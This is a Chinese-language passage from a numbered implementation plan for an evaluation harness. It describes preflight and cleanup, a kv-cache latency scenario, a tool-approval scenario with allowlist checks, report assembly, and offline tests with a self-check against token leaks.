4. 预检 `server.getConfig`；临时项目创建 + `project add` + shell 快照匹配 projectId；统一 `finally` 清理与 `cleanup` 记录。
5. `kv-cache` 场景：订阅→同步→派发→run 绑定→TTFT（stream/final）→终止→bounded 快照→双用量/比率/checks。
6. `tool-approval` 场景：pending 登记、命令提取与重算、allowlist 判定、每 requestId 一次 respond、延迟/命令执行/回复/用量/checks。
7. 报告组装 `t3-codian-eval/v1` + `validateReport` + `summarizeReport` + `--out` 写出 + 退出码；确保失败/超时仍写报告并清理。
8. 自查：日志/摘要/报告无 token/ticket/wsUrl 泄漏；并发与乱序纯函数测试；交 `impl-tests` 写 `tests/t3-eval.test.ts`（仅 `--dry-run`/`--self-test`/纯函数，不触网）。
